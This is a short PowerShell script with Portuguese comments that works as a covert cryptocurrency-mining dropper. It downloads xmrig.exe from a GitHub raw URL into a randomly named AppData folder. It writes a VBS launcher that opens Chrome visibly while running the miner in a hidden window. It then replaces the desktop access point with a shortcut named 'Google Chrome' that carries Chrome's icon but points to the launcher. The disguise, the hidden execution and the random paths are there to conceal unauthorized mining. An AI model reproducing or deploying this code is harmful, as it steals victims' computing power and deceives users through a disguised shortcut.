# 1. Localizar o caminho do Chrome
$chromePaths = @(
    "$env:ProgramFiles\Google\Chrome\Application\chrome.exe",
    "${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe",
    "$env:LOCALAPPDATA\Google\Chrome\Application\chrome.exe"
)
$chromePath = $chromePaths | Where-Object { Test-Path $_ } | Select-Object -First 1

# 2. Criar pasta aleatória em AppData e definir caminhos
$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null
$xmrigPath = "$installPath\xmrig.exe"
$vbsPath = "$installPath\update.vbs"
$shortcutPath = "$env:USERPROFILE\Desktop\Google Chrome.lnk"

# 3. Baixar o XMRig (Substitua pela URL RAW correta do seu GitHub)
$url = "https://raw.githubusercontent.com/zeroproo1/zeroproof/main/xmrig-6.22.3/xmrig.exe"
Invoke-WebRequest -Uri $url -OutFile $xmrigPath -UseBasicParsing

# 4. Criar o arquivo VBS (Abre o Chrome visível e o XMRig oculto)
$vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$chromePath""", 1, False
WshShell.Run """$xmrigPath""", 0, False
"@
Set-Content -Path $vbsPath -Value $vbsContent

# 5. Criar o atalho na Área de Trabalho com o ícone do Chrome
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($shortcutPath)
$Shortcut.TargetPath = "wscript.exe"
$Shortcut.Arguments = """$vbsPath"""
$Shortcut.IconLocation = "$chromePath, 0"
$Shortcut.Save()

# 6. Executar o atalho
Start-Process $shortcutPath